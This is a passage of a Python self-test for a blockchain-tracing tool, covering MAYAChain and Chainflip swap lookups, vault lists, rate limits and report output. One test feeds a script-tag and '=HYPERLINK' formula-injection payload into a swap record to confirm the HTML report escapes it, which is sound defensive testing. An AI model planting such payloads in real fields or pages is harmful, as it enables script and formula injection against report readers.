    check("... stored under both hashes with protocol mayachain", st208 and st208["protocol"] == "mayachain"
          and (store200.swap_get(M_OUT) or {}).get("protocol") == "mayachain")
    tc199.reset(); ASK208.clear()
    again208 = tc199.lookup(M_OUT)
    check("a second run asks neither Midgard", ASK208 == [] and again208["protocol"] == "mayachain" and again208["reason"] == "stored")
    t208 = tc199.lookup(M_OUT, "thorchain")
    check("asking THORChain by name ignores a MAYAChain row stored for the hash",
          t208["status"] == "none" and t208["reason"] == "THORChain's Midgard has no record of this transaction"
          and ASK208 == [("thorchain", M_OUT)], str((t208, ASK208)))
    clear208()
    tc208 = tc199.lookup(IN_H)
    check("a memo hash THORChain knows is not asked of MAYAChain", ASK208 == [("thorchain", IN_H)] and tc208["protocol"] == "thorchain")
    clear208()
    n208 = tc199.lookup("77" * 32)
    check("neither knows it: both asked, the line says neither has a record, nothing stored",
          n208["status"] == "none" and n208["reason"] == "neither THORChain's nor MAYAChain's Midgard has a record of this transaction"
          and len(ASK208) == 2 and store200.swap_get("77" * 32) is None, str(n208))
    clear208()
    FAIL208["thorchain"] = "Midgard: 503"
    f208 = tc199.lookup(M_OUT)
    check("THORChain failing (503) does not fall through to MAYAChain",
          ASK208 == [("thorchain", M_OUT)] and f208["status"] == "not_looked_up" and f208["reason"] == "Midgard: 503"
          and tc199.not_looked_up_text(f208) == "THORChain swap not looked up (Midgard: 503)", str(f208))
    clear208()
    FAIL208["mayachain"] = "MAYAChain Midgard: 503"
    m208 = tc199.lookup(M_IN, "mayachain")
    ok208 = tc199.lookup(IN_H, "thorchain")
    m2_208 = tc199.lookup(M_OUT, "mayachain")
    check("MAYAChain down: its lines say so, THORChain lookups go on, no second MAYAChain request",
          m208["status"] == "not_looked_up" and tc199.not_looked_up_text(m208) == "MAYAChain swap not looked up (MAYAChain Midgard: 503)"
          and ok208["status"] == "found" and m2_208["status"] == "not_looked_up"
          and ASK208 == [("mayachain", M_IN), ("thorchain", IN_H)], str(ASK208))
    fall208 = tc199.lookup("55" * 32)
    check("a memo hash THORChain has no record of, with MAYAChain down, says both",
          fall208["status"] == "not_looked_up"
          and fall208["reason"] == "THORChain's Midgard has no record of this transaction; MAYAChain Midgard: 503", str(fall208))
    clear208()
    tc199.reset(cap=1)
    c1_208 = tc199.lookup("66" * 32)
    c2_208 = tc199.lookup("67" * 32)
    check("the cap counts transactions: a hash asked of both Midgards is one lookup",
          len(ASK208) == 2 and c1_208["status"] == "none" and c2_208["reason"] == "cap 1 reached; --max-swaps", str(ASK208))
finally:
    mg201.actions_by_txid = real_by_txid208
    clear208()

CALLS208 = []


def net208(url, params=None, timeout=None, headers=None):
    CALLS208.append(url)
    raise requests201.ConnectionError(f"selftest: cannot reach {url}")


saved208 = (requests201.get, os.environ.get("CHAINRECON_MAYA_MIDGARD_URL"))
try:
    requests201.get = net208
    time201.sleep = lambda s: None
    check("MAYAChain's default host", mg201.host("mayachain") == "midgard.mayachain.info"
          and mg201.base_url("mayachain") == "https://midgard.mayachain.info/v2")
    check("CHAINRECON_MAYA_MIDGARD_URL is an endpoint variable (redacted in errors)",
          "CHAINRECON_MAYA_MIDGARD_URL" in config162.ENDPOINT_VARS)
    os.environ["CHAINRECON_MAYA_MIDGARD_URL"] = "https://maya.example/SECRETPATH/v2?key=SECRETQ"
    tc199.reset()
    e208 = tc199.lookup("0x" + "ab" * 32, "mayachain")
    check("a custom MAYAChain Midgard replaces the host; its failure names MAYAChain, without path or query",
          CALLS208 and CALLS208[0].startswith("https://maya.example/") and e208["reason"] == "MAYAChain Midgard: unreachable"
          and "SECRET" not in str(e208), str((e208, CALLS208[:1])))
finally:
    requests201.get = saved208[0]
    time201.sleep = real_sleep201
    if saved208[1] is None:
        os.environ.pop("CHAINRECON_MAYA_MIDGARD_URL", None)
    else:
        os.environ["CHAINRECON_MAYA_MIDGARD_URL"] = saved208[1]
    tc199.reset()

section("209. MAYAChain legs: affiliate payout flagged apart, CACAO in 1e10 and MAYA in 1e4, trade assets stay on MAYAChain, RUNE and ZEC not read, ARB.ETH traced on arbitrum, pending refund (add-mayachain-swaps 2.2)")
l209 = tc199.legs(MOK208, "mayachain")
check("BTC → ETH: one payout on eth with its tx; the flagged affiliate CACAO payout kept apart",
      l209["protocol"] == "mayachain" and len(l209["out"]) == 1 and l209["out"][0]["chain"] == "eth"
      and l209["out"][0]["txid"] == M_OUT and len(l209["affiliate"]) == 1
      and abs(l209["affiliate"][0]["amount"] - 8.9089824431) < 1e-9, str(l209)[:300])
t209 = tc199.swap_text(l209)
check("the line names MAYAChain", t209.startswith(f"MAYAChain swap: 0.0016706 BTC → 0.05953971 ETH to {EVM_DEST} on eth, tx 9C9C")
      and t209.endswith("(success, streaming)"), t209)
check("the payout gets a trace command on eth", tc199.follow_command(l209["out"][0]) == f"chainrecon trace {EVM_DEST} --chain eth")
units209 = tc199.legs(mact208(ins=[{"address": "maya1x", "coins": [{"amount": "50000", "asset": "MAYA.MAYA"}], "txID": "01" * 32}],
                              outs=[{"address": "maya1x", "coins": [{"amount": "1352175459168", "asset": "MAYA.CACAO"}], "txID": ""}]),
                      "mayachain")
check("MAYA in 1e4 and CACAO in 1e10; native CACAO to maya1 stays on MAYAChain",
      abs(units209["in"][0]["amount"] - 5.0) < 1e-12 and abs(units209["out"][0]["amount"] - 135.2175459168) < 1e-9
      and "stays on MAYAChain at maya1x (native)" in tc199.swap_text(units209), tc199.swap_text(units209))
check("the same amounts read as THORChain's stay in 1e8 (the divisors are MAYAChain's)",
      tc199._amount({"amount": "100000000", "asset": "MAYA.CACAO"}, "thorchain") == 1.0)
tr209 = tc199.legs(mact208(outs=[{"address": "maya18p3z7p9", "coins": [{"amount": "93894", "asset": "BTC~BTC"}], "txID": ""},
                                 {"address": "maya18p3z7p9", "coins": [{"amount": "93894", "asset": "BTC~BTC"}], "txID": M_IN}]),
                   "mayachain")
check("a trade asset stays on MAYAChain, said once, no command",
      len(tr209["out"]) == 1 and "stays on MAYAChain at maya18p3z7p9 (trade asset)" in tc199.swap_text(tr209)
      and tc199.follow_command(tr209["out"][0]) is None, tc199.swap_text(tr209))
rune209 = tc199.legs(mact208(outs=[{"address": "thor1abc", "coins": [{"amount": "100000000", "asset": "THOR.RUNE"}], "txID": "EE" * 32},
                                   {"address": "t1NCVaxtK1SPSCrEHSREdAJmeVZDJtV91S1", "coins": [{"amount": "17500587", "asset": "ZEC.ZEC"}], "txID": "ED" * 32}]),
                     "mayachain")
check("RUNE on THORChain and ZEC are legs on chains ChainRecon does not read, with no command",
      "1 RUNE to thor1abc on THOR (not read by ChainRecon)" in tc199.swap_text(rune209)
      and "on ZEC (not read by ChainRecon)" in tc199.swap_text(rune209)
      and all(tc199.follow_command(x) is None for x in rune209["out"]), tc199.swap_text(rune209))
check("the same RUNE payout read as THORChain's stays on THORChain (its native asset)",
      "stays on THORChain at thor1abc" in tc199.swap_text(tc199.legs(mact208(outs=[{"address": "thor1abc", "coins": [{"amount": "1", "asset": "THOR.RUNE"}], "txID": ""}]))))
arb209 = tc199.legs(mact208(outs=[{"address": ARB_ME, "coins": [{"amount": "39037", "asset": "ARB.ETH"}], "txID": "AC" * 32}]), "mayachain")
check("an ARB.ETH payout is on arbitrum and traced there",
      arb209["out"][0]["chain"] == "arbitrum" and tc199.follow_command(arb209["out"][0]) == f"chainrecon trace {ARB_ME} --chain arbitrum")
pr209 = tc199.legs(mact208(typ="refund", status="pending", outs=[], reason="emit asset 6729232 less than price limit 6733941"), "mayachain")
check("a pending refund with no payout says pending and quotes the reason",
      tc199.swap_text(pr209) == "MAYAChain swap refunded: 0.0016706 BTC back to " + BTC_ME
      + ' (reason: "emit asset 6729232 less than price limit 6733941")', tc199.swap_text(pr209))

section("210. Store version 17: thorchain_swaps gains a protocol column, rows stored before stay THORChain's (add-mayachain-swaps 2.3)")
import sqlite3 as sqlite210
real_db210 = store200.DB_PATH
dir210 = Path198(tempfile.mkdtemp(prefix="cr210-"))
try:
    store200.DB_PATH = dir210 / "transfers.sqlite"
    c210 = sqlite210.connect(store200.DB_PATH)
    c210.executescript("CREATE TABLE thorchain_swaps (txid TEXT PRIMARY KEY, status TEXT, fetched_at INTEGER, payload TEXT) WITHOUT ROWID;"
                       "INSERT INTO thorchain_swaps VALUES ('OLD', 'success', 1, '[]');")
    c210.execute("PRAGMA user_version=16"); c210.commit(); c210.close()
    c210 = store200._conn()
    v210 = c210.execute("PRAGMA user_version").fetchone()[0]
    cols210 = [r[1] for r in c210.execute("PRAGMA table_info(thorchain_swaps)")]
    c210.close()
    check("a version-16 store is upgraded to 17 with the protocol column",
          v210 >= 17 and "protocol" in cols210, str((v210, cols210)))
    check("a row stored before reads as THORChain's", (store200.swap_get("OLD") or {}).get("protocol") == "thorchain")
    store200.swap_put(["NEW"], "success", [], "mayachain")
    check("a MAYAChain row keeps its protocol", store200.swap_get("NEW")["protocol"] == "mayachain")
    store200.DB_PATH = dir210 / "fresh.sqlite"
    c210 = store200._conn()
    cols210 = [r[1] for r in c210.execute("PRAGMA table_info(thorchain_swaps)")]
    c210.close()
    check("a new store has the column too", "protocol" in cols210)
finally:
    store200.DB_PATH = real_db210

section("211. Outputs: trace through MAYAChain's router, --direction in on a MAYAChain payout, crosschain, report and investigate; mayachain HASH/ADDRESS; thorchain HASH does not fall through (add-mayachain-swaps 3.1–3.2)")
D_IN, D_OUT = "4D" * 32, "5E" * 32
MDEP211 = mact208(ins=[{"address": EVM_ME, "coins": [{"amount": "100000000", "asset": "ETH.ETH"}], "txID": D_IN}],
                  outs=[{"address": BTC_ME, "coins": [{"amount": "3000000", "asset": "BTC.BTC"}], "txID": D_OUT}],
                  memo="=:b:" + BTC_ME)
MAYA_ANS208.update({D_IN: [MDEP211], D_OUT: [MDEP211]})
ROWS211 = {"eth": [{"from": EVM_ME, "to": MAYA_ETH, "value": 1.0, "timestamp": 1_795_847_000, "hash": "0x" + D_IN.lower(), "symbol": "ETH"}],
           "btc": [{"from": VAULT, "to": BTC_ME, "value": 0.03, "timestamp": 1_795_848_000, "hash": D_OUT.lower(), "symbol": "BTC", "thorchain": "payout"}]}


def hist211(addr, chain="eth", limit=1000, asset=None, **kw):
    if asset:
        return []
    return [r for r in ROWS211.get(chain, []) if addr in (r["from"], r["to"])]


ADDR211 = []


def by_addr211(address, pages, protocol="thorchain"):
    ADDR211.append((protocol, address, pages))
    return {"actions": [MOK208], "more": False}


saved211 = (chains.transfers, prices.native_price, mg201.actions_by_txid, mg201.actions_by_address)
try:
    chains.transfers, prices.native_price = hist211, (lambda c="eth": None)
    mg201.actions_by_txid, mg201.actions_by_address = by_txid208, by_addr211
    clear208()
    tree211, f211 = trace204.build(EVM_ME, "eth", 3, 3)
    text211 = report204._tree_text(tree211)
    check("the edge into MAYAChain's router shows the MAYAChain swap and the command on Bitcoin; only MAYAChain asked",
          f"MAYAChain swap: 1 ETH → 0.03 BTC to {BTC_ME} on btc" in text211
          and f"continue there: chainrecon trace {BTC_ME} --chain btc" in text211
          and "MAYAChain router" in text211 and ASK208 == [("mayachain", D_IN)], text211 + str(ASK208))
    links211 = [f for f in f211 if f.get("kind") == "link"]
    check("the finding: kind link, method mayachain-midgard, risk 0, source names MAYAChain's record and host",
          len(links211) == 1 and links211[0]["method"] == "mayachain-midgard" and links211[0]["risk"] == 0
          and links211[0]["protocol"] == "mayachain" and links211[0]["type"] == "mayachain-swap"
          and links211[0]["source"] == "MAYAChain's own record of the swap, read from Midgard (midgard.mayachain.info)",
          str(links211)[:300])
    clear208()
    treein211, _ = trace204.build(BTC_ME, "btc", 2, 3, direction="in")
    con211 = Console204(record=True, width=400)
    con211.print(treein211)
    textin211 = " ".join(con211.export_text().split())
    check("--direction in: a Bitcoin payout THORChain does not know is found in MAYAChain; its vault named as MAYAChain's",
          f"came from a MAYAChain swap: 1 ETH from {EVM_ME} on eth" in textin211 and "MAYAChain vault — not followed" in textin211
          and ASK208 == [("thorchain", D_OUT), ("mayachain", D_OUT)], textin211 + str(ASK208))
    clear208()
    d211, raw211, dig211 = report204.build(EVM_ME, "eth", 3, 3)
    html211 = report204.render_html(d211, raw211, dig211, "x.json")
    check("report: the link in cross_chain_links, the HTML line names MAYAChain",
          len(d211["cross_chain_links"]) == 1 and "MAYAChain swap: 1 ETH" in html211 and "MAYAChain" in report204._LINKS_INTRO)
    clear208()
    FAIL208["mayachain"] = "MAYAChain Midgard: 503"
    dn211, rawn211, dign211 = report204.build(EVM_ME, "eth", 3, 3)
    check("report: a failed MAYAChain lookup reads as MAYAChain's",
          report204._link_lines(dn211["cross_chain_links"][0])[0] == "MAYAChain swap not looked up (MAYAChain Midgard: 503)",
          str(report204._link_lines(dn211["cross_chain_links"][0])))
    clear208()
    g211 = inv204.build_guidance(inv204.analyse(EVM_ME, "eth", None, 3, 3))
    check("investigate says the funds were swapped through MAYAChain", "swapped through MAYAChain to another blockchain" in g211["headline"],
          g211["headline"])
    clear208()
    cc211 = " ".join(Runner205().invoke(cli205.app, ["crosschain", EVM_ME, "--chain", "eth"]).output.split())
    check("crosschain lists the MAYAChain swap under the protocols' records",
          "Cross-chain swaps" in cc211 and "MAYAChain swap: 1 ETH" in cc211 and ASK208[0] == ("mayachain", D_IN), cc211[:400])
    clear208()
    mh211 = " ".join(Runner205().invoke(cli205.app, ["mayachain", "0x" + D_IN.lower()]).output.split())
    check("mayachain HASH asks MAYAChain only", "Asking MAYAChain's Midgard (midgard.mayachain.info) about this transaction hash" in mh211
          and "MAYAChain swap: 1 ETH" in mh211 and ASK208 == [("mayachain", D_IN)], mh211 + str(ASK208))
    clear208()
    th211 = " ".join(Runner205().invoke(cli205.app, ["thorchain", D_OUT]).output.split())
    check("thorchain HASH of a MAYAChain swap asks THORChain only and says it has no record",
          "THORChain's Midgard has no record of this transaction" in th211 and ASK208 == [("thorchain", D_OUT)], th211 + str(ASK208))
    clear208()
    ma211 = " ".join(Runner205().invoke(cli205.app, ["mayachain", BTC_ME, "--pages", "3"]).output.split())
    check("mayachain ADDRESS says the address is sent to MAYAChain's Midgard and lists its swaps",
          "Asking MAYAChain's Midgard (midgard.mayachain.info) about this address: the address is sent to that host" in ma211
          and "MAYAChain swap: 0.0016706 BTC" in ma211 and ADDR211 == [("mayachain", BTC_ME, 3)], ma211[:400])
    mj211 = json198.loads(Runner205().invoke(cli205.app, ["mayachain", BTC_ME, "--json"]).output)
    check("mayachain --json names the protocol and its source", mj211["protocol"] == "mayachain"
          and mj211["source"].startswith("MAYAChain's own record") and mj211["swaps"][0]["protocol"] == "mayachain")
    ADDR211.clear()
    mo211 = " ".join(Runner205().invoke(cli205.app, ["--offline", "mayachain", BTC_ME]).output.split())
    check("mayachain ADDRESS --offline asks nothing", not ADDR211 and "working offline" in mo211)
    hostile211 = tc199.legs(mact208(memo="=<script>alert(1)</script>", typ="refund", outs=[],
                                    reason="=HYPERLINK(\"http://x\")<script>alert(1)</script>"), "mayachain")
    fh211 = {**links211[0], "swaps": [hostile211], "looked_up": "found"}
    hh211 = report204.render_html({**d211, "cross_chain_links": [fh211]}, raw211, dig211, "x.json")
    check("hostile MAYAChain text is escaped in the case HTML", "<script>alert(1)" not in hh211 and "&lt;script&gt;alert(1)" in hh211)
finally:
    chains.transfers, prices.native_price, mg201.actions_by_txid, mg201.actions_by_address = saved211
    clear208()


# ---------------------------------------------------------------- add-chainflip-swaps
section("212. Chainflip vaults: shipped list loads, EVM and Tron Vaults from the docs, Bitcoin vaults with first/last seen, curated labels of entity chainflip (add-chainflip-swaps 1.1)")
from chainrecon import chainflip as cf212
from chainrecon.fetchers import chainflip as cff212
doc212 = json198.loads((Path198(cf212.__file__).parent / "labels" / "chainflip_vaults.json").read_text(encoding="utf-8"))
v212 = doc212.get("vaults") or []
CF_ETH = "0xf5e10380213880111522dd0efd3dbb45b9f62bcc"
CF_ARB = "0x79001a5e762f3befc8e5871b42f6734e00498920"
CF_TRON = "TEcDijvKSXcfWT7S6rd44H5vNgufm7Y4XC"
check("chainflip_vaults.json has a source, a date, and Vaults on eth, arbitrum, bsc and tron",
      doc212.get("source") and doc212.get("fetched")
      and {(v["chain"], v["address"]) for v in v212} >= {("eth", CF_ETH), ("arbitrum", CF_ARB), ("bsc", CF_ARB), ("tron", CF_TRON)},
      str(doc212)[:300])
btc212 = [v for v in v212 if v["chain"] == "btc"]
check("Bitcoin vaults: valid bc1p addresses, unique, each with first and last seen, exactly one current",
      btc212 and all(addresses.validate(v["address"], "btc")[0] and v["address"].startswith("bc1p")
                     and v.get("first_seen") and v.get("last_seen") for v in btc212)
      and len({v["address"] for v in btc212}) == len(btc212) and sum(1 for v in btc212 if v.get("current")) == 1,
      str(btc212[:2]))
check("every entry is unique per chain; EVM addresses lower-case 0x + 40 hex; the Tron Vault valid",
      len({(v["chain"], v["address"]) for v in v212}) == len(v212)
      and all(len(v["address"]) == 42 and v["address"] == v["address"].lower() for v in v212 if v["chain"] in ("eth", "arbitrum", "bsc"))
      and addresses.validate(CF_TRON, "tron")[0])
check("a Vault is recognised on its own chain only, in any letter case on EVM",
      cf212.is_vault(CF_ETH.upper().replace("0X", "0x"), "eth") and cf212.is_vault(CF_TRON, "tron")
      and not cf212.is_vault(CF_ETH, "polygon") and not cf212.is_vault("0x" + "1" * 40, "eth")
      and cf212.is_vault(btc212[0]["address"], "btc"))
hit212 = labels199.lookup(CF_ETH)
check("labels: the Ethereum Vault is a curated bridge label 'Chainflip: Vault' of entity chainflip, its source naming the docs",
      hit212 and hit212["type"] == "bridge" and hit212["name"] == "Chainflip: Vault"
      and (hit212.get("entity") or {}).get("id") == "chainflip" and "docs.chainflip.io" in (hit212.get("source") or ""),
      str(hit212)[:300])
hitb212 = labels199.lookup(btc212[0]["address"])
check("labels: a Bitcoin vault says it is one epoch's vault and when it was seen",
      hitb212 and hitb212["name"] == "Chainflip: Vault" and "one Chainflip epoch" in (hitb212.get("source") or "")
      and "seen " in (hitb212.get("source") or ""), str(hitb212)[:300])

section("213. Chainflip marks: a row to a Vault is a deposit, from it a payout; a Bitcoin vault swap by its OP_RETURN version byte, stored and found offline; a channel only when the next hop passes the funds to a Vault (add-chainflip-swaps 1.2)")
CF_BTC_VAULT = "bc1pypc0kf38v59qhkf0h4nnhxqtn7yjxukpaakasge76azn6hnzrvusyssp94"
cf212._load()
had213 = CF_BTC_VAULT in cf212._vaults.get("btc", set())
cf212._vaults.setdefault("btc", set()).add(CF_BTC_VAULT)
CHAN = "0x08db13fc27eca8d04ac91b135e168f15e81eb045"
check("EVM: a row to the Vault is a deposit, from it a payout, elsewhere nothing",
      cf212.row_kind({"from": EVM_ME, "to": CF_ETH, "value": 1}, "eth", EVM_ME) == "deposit"
      and cf212.row_kind({"from": CF_ETH, "to": EVM_ME, "value": 1}, "eth", EVM_ME) == "payout"
      and cf212.row_kind({"from": EVM_ME, "to": CHAN, "value": 1}, "eth", EVM_ME) is None
      and cf212.row_kind({"from": EVM_ME, "to": CF_ETH, "value": 1}, "polygon", EVM_ME) is None)


def cfopret213(hexdata):
    return {"scriptpubkey_type": "op_return", "value": 0,
            "scriptpubkey_asm": f"OP_RETURN OP_PUSHBYTES_{len(hexdata) // 2} {hexdata}"}


CF_PAYLOAD = "0103d56fb87c1ca6d711242b9e5ccfa379fe1070977064003fce8d5c0100000000000000000000003201000200000000"
# a deposit address that is not in the vault list (a synthetic valid Taproot address: the live
# vault swap's own deposit address bc1pz608… is a listed vault-swap address since
# add-chainflip-vault-swap-addresses)
CF_DEP_ADDR = "bc1pte09uhj7te09uhj7te09uhj7te09uhj7te09uhj7te09uhj7te0qclp5hj"
CF_TX, TC_TX, TXT_TX, V2_TX = "f1" * 32, "f2" * 32, "f3" * 32, "f4" * 32
TXS213 = [tx200(CF_TX, BTC_ME, CF_DEP_ADDR, 9_998_996, [cfopret213(CF_PAYLOAD)]),
          tx200(TC_TX, BTC_ME, VAULT, 5_000_000, [opret200("=:ETH.ETH:0x" + "ab" * 20)]),
          tx200(TXT_TX, BTC_ME, CF_DEP_ADDR, 1_000_000, [opret200("hello")]),
          tx200(V2_TX, BTC_ME, CF_DEP_ADDR, 1_000_000, [cfopret213("02" + CF_PAYLOAD[2:])])]
check("tx_mark: version byte 0x01 in output 1 is a vault swap; a THORChain memo, plain text, another version, or an OP_RETURN in output 0 are not",
      [cf212.tx_mark(t) for t in TXS213] == ["deposit", None, None, None]
      and cf212.tx_mark({"vout": [cfopret213(CF_PAYLOAD), {"scriptpubkey_type": "v0_p2wpkh"}]}) is None)
saved213 = (btc200.raw_txs, chains.transfers, chains.OFFLINE)
try:
    btc200.raw_txs = lambda address, max_txs=500, chain="btc": TXS213
    chains.transfers = real_transfers
    rows213 = REAL_UTXO["transfers"](BTC_ME, 1000, chain="btc")
    by213 = {r["hash"]: (r.get("chainflip"), r.get("thorchain")) for r in rows213}
    check("Bitcoin rows: the vault swap is marked chainflip, the THORChain deposit keeps its own mark only",
          by213[CF_TX] == ("deposit", None) and by213[TC_TX] == (None, "deposit") and by213[TXT_TX] == (None, None)
          and by213[V2_TX] == (None, None), str(by213))
    ltc213 = REAL_UTXO["transfers"](BTC_ME, 1000, chain="ltc")
    check("Litecoin rows are never marked as Chainflip's", not any(r.get("chainflip") for r in ltc213))
    store200.save("btc", BTC_ME, rows213)
    c213 = store200._conn()
    m213 = dict(c213.execute("SELECT tx_hash, kind FROM thorchain_marks WHERE chain='btc' AND tx_hash IN (?,?)", (CF_TX, TC_TX)).fetchall())
    c213.close()
    check("the vault swap is stored in the marks table under kind chainflip", m213 == {CF_TX: "chainflip", TC_TX: "deposit"}, str(m213))
    chains.OFFLINE = True
    st213 = {r["hash"]: r for r in chains.transfers(BTC_ME, "btc")}
    check("offline, stored rows are recognised: the vault swap is Chainflip's deposit and not THORChain's",
          cf212.row_kind(st213[CF_TX], "btc", BTC_ME) == "deposit" and tc199.row_kind(st213[CF_TX], "btc", BTC_ME) is None
          and cf212.row_kind(st213[TC_TX], "btc", BTC_ME) is None, str(st213.get(CF_TX)))
finally:
    btc200.raw_txs, chains.transfers, chains.OFFLINE = saved213

ROWS213 = [{"from": CHAN, "to": CF_ETH, "value": 5000.0, "timestamp": 2_000, "hash": "0x" + "a6" * 32, "symbol": "USDT"},
           {"from": "0x" + "99" * 20, "to": CHAN, "value": 5000.0, "timestamp": 1_900, "hash": "0x" + "92" * 32, "symbol": "USDT"}]
OTHER213 = "0x" + "44" * 20
saved213b = chains.transfers
try:
    chains.transfers = lambda addr, chain="eth", limit=1000, asset=None, **kw: [r for r in ROWS213 if addr in (r["from"], r["to"])]
    dep213 = [{"from": EVM_ME, "to": CHAN, "value": 5000.0, "timestamp": 1_950, "hash": "0x" + "72" * 32}]
    late213 = [{"from": EVM_ME, "to": CHAN, "value": 5000.0, "timestamp": 2_100, "hash": "0x" + "73" * 32}]
    check("a deposit the next hop passed on to the Vault afterwards is a channel deposit; one after the last pass-on is not",
          cf212.channel_rows(dep213, CHAN, "eth") == dep213 and cf212.channel_rows(late213, CHAN, "eth") == [])
    check("an address that passes funds elsewhere is no channel; a Vault itself is no channel",
          cf212.channel_rows(dep213, OTHER213, "eth") == [] and cf212.channel_rows(dep213, CF_ETH, "eth") == [])
finally:
    chains.transfers = saved213b
from chainrecon import cluster as cluster213
check("a Chainflip Vault is a service to clustering: kept as a member, never read further",
      "bridge" in cluster213.SERVICE_TYPES and cluster213._service(CF_ETH) != "")

section("214. Chainflip status API: hash forms, no record on 404/400, 429 stops Chainflip for the run while THORChain goes on, pacing, shared --max-swaps, custom URL redacted (add-chainflip-swaps 2.1)")
check("hash forms: 0x on EVM chains, bare lower-case hex on Bitcoin and Tron",
      cf212.lookup_hash("AB" * 32, "eth") == "0x" + "ab" * 32 and cf212.lookup_hash("0x" + "AB" * 32, "btc") == "ab" * 32
      and cf212.lookup_hash("EB" * 32, "tron") == "eb" * 32)
CALLS214, ANS214 = [], {}


class Resp214:
    def __init__(self, code, body):
        self.status_code, self._body, self.headers = code, body, {}

    def json(self):
        return self._body

    def raise_for_status(self):
        if self.status_code >= 400:
            raise requests201.HTTPError(response=self)


def net214(url, params=None, timeout=None, headers=None):
    CALLS214.append(url)
    code, body = ANS214.get(url.rsplit("/", 1)[-1], (404, {"message": "resource not found"}))
    return Resp214(code, body)


saved214 = (requests201.get, os.environ.get("CHAINRECON_CHAINFLIP_URL"), os.environ.get("CHAINRECON_CHAINFLIP_PACE"),
            http201.MIN_INTERVAL.copy(), time201.sleep, mg201.actions_by_txid)
try:
    requests201.get = net214
    time201.sleep = lambda s: None
    chains.OFFLINE = chains.FORCE_FRESH = False      # an earlier CLI run may have left --offline set
    tc199.reset()
    check("default host and pace", cff212.host() == "chainflip-swap.chainflip.io" and cff212.pace() == 4.0)
    os.environ["CHAINRECON_CHAINFLIP_PACE"] = "0.2"
    check("a pace under one second is raised to one", cff212.pace() == 1.0)
    os.environ.pop("CHAINRECON_CHAINFLIP_PACE")
    check("404 and 400 are no record; the request carries only the id",
          cff212.swap("0x" + "11" * 32) is None and CALLS214[-1] == "https://chainflip-swap.chainflip.io/v2/swaps/0x" + "11" * 32
          and (ANS214.update({"123": (400, {"message": "invalid swap id"})}) or cff212.swap("123") is None))
    check("requests to the host are spaced at the pace by the shared HTTP layer",
          http201.MIN_INTERVAL.get("chainflip-swap.chainflip.io") == 4.0)
    ANS214["0x" + "22" * 32] = (429, {"message": "Too many requests, please try again later"})
    CALLS214.clear()
    r214 = cf212.lookup("0x" + "22" * 32, "eth")
    r214b = cf212.lookup("0x" + "33" * 32, "eth")
    check("429: said as rate-limited, not retried, and later Chainflip swaps are not asked in this run",
          r214["status"] == "not_looked_up" and r214["reason"] == "rate-limited" and len(CALLS214) == 1
          and r214b["reason"] == "rate-limited" and cf212.not_looked_up_text(r214b) == "Chainflip swap not looked up (rate-limited)",
          str((r214, CALLS214)))
    TC214 = []
    mg201.actions_by_txid = lambda txid, protocol="thorchain": TC214.append(txid) or []
    t214 = tc199.lookup("0x" + "44" * 32, "thorchain")
    check("THORChain lookups go on after Chainflip is rate-limited", TC214 == [("44" * 32).upper()] and t214["status"] == "none", str(TC214))
    tc199.reset(cap=1)
    tc199.lookup("0x" + "55" * 32, "thorchain")
    c214 = cf212.lookup("0x" + "66" * 32, "eth")
    check("--max-swaps is shared: a THORChain lookup uses the cap and the Chainflip swap says so",
          c214["status"] == "not_looked_up" and "cap 1 reached" in c214["reason"] and tc199.unasked() == 1, str(c214))
    tc199.reset()
    os.environ["CHAINRECON_CHAINFLIP_URL"] = "https://cf.example/SECRETPATH?key=SECRETQ"

    def down214(url, params=None, timeout=None, headers=None):
        CALLS214.append(url)
        raise requests201.ConnectionError(f"selftest: cannot reach {url}")
    requests201.get = down214
    CALLS214.clear()
    e214 = cf212.lookup("0x" + "77" * 32, "eth")
    check("a custom endpoint replaces the host; its failure says unreachable, without path or query",
          CALLS214 and CALLS214[0].startswith("https://cf.example/") and e214["reason"] == "Chainflip status API: unreachable"
          and "SECRET" not in json198.dumps(e214), str(e214))
finally:
    requests201.get = saved214[0]
    for k214, v214 in (("CHAINRECON_CHAINFLIP_URL", saved214[1]), ("CHAINRECON_CHAINFLIP_PACE", saved214[2])):
        if v214 is None:
            os.environ.pop(k214, None)
        else:
            os.environ[k214] = v214
    http201.MIN_INTERVAL.clear(); http201.MIN_INTERVAL.update(saved214[3])
    time201.sleep, mg201.actions_by_txid = saved214[4], saved214[5]
    tc199.reset()

section("215. Chainflip legs from live answers: decimals per chain and asset, channel and vault swaps, Tron and Bitcoin, Polkadot not read, refund and failure said (add-chainflip-swaps 2.2)")
CF_ANS = {
    "eth_vault": {"state": "COMPLETED", "swapId": "2100000", "srcChain": "Ethereum", "srcAsset": "USDT", "destChain": "Ethereum", "destAsset": "ETH", "destAddress": "0x29cf41956fc4d95e9129d3c999ff9e029b73e6e6", "deposit": {"amount": "780000000", "txRef": "0x7020c416342c826d92ce26cc48daad683f40b8acc717e532c36b20c26536aa92"}, "swapEgress": {"amount": "425204263782313004", "txRef": "0xeaba3d9df91156322571a2c91ed188ff28015a05bbfb57ca48967f3779d41bc4"}},
    "eth_chan": {"state": "COMPLETED", "swapId": "2126115", "srcChain": "Ethereum", "srcAsset": "USDT", "destChain": "Bitcoin", "destAsset": "BTC", "destAddress": "bc1qpwmujk5huuw6kmcy9mypsthpvyh8w7e5y7rn9m", "deposit": {"amount": "5000000000", "txRef": "0x7210d095dc5fc9909dc91251d710c839cf6a6d24ff33bd39b897ef8f3c85faef", "witnessedAt": 1795203000000}, "swapEgress": {"amount": "8550786", "txRef": "403e9d4c291d3b518439bb8d3f1db3940b30ae8930ef103bf99d1ff2600e3fe8"}, "depositChannel": {"id": "15781253-Ethereum-49488", "depositAddress": "0x08db13fc27eca8d04ac91b135e168f15e81eb045", "createdAt": 1795202898000}, "estimatedDurationsSeconds": {"swap": 12}, "brokers": [{"account": "cF" + "x" * 40}]},
    "tron_chan": {"state": "COMPLETED", "swapId": "2128141", "srcChain": "Tron", "srcAsset": "USDT", "destChain": "Bitcoin", "destAsset": "BTC", "destAddress": "bc1qfdzzzs2gw3vw6lxc25uqr5eh9phvjynj89n0zy", "deposit": {"amount": "10096015317", "txRef": "ebe70d8534ac4845bcb0c6d62b67859b1cc8dbb329d02f7dda5550d84f70e069"}, "swapEgress": {"amount": "16968812", "txRef": "05c0b44c4d8e44f6a95eb6ab360c58ca4cd51d2597e1c463193943f0381aac40"}, "depositChannel": {"id": "15783197-Tron-21637", "depositAddress": "TCRvphrFSLFKBFwXeeztMAFEKpCPdBJkZb", "createdAt": 1795214568000}},
